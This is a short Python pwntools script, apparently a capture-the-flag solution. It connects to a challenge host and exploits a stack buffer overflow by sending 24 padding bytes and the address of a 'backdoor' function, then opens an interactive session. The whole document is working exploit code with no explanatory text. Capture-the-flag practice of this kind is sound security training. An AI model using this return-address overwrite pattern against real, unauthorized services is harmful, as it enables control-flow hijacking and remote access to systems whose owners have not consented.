from  pwn import *
host="7fsnithlsepq5p7invkl35dssu.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
backdoor=0x4006E6
payload  = b'A' * 24+p64(backdoor)
#  开始
r.sendlineafter(b"length of your name:",b"32")
r.sendafter(b"What's u name?", payload)
r.interactive()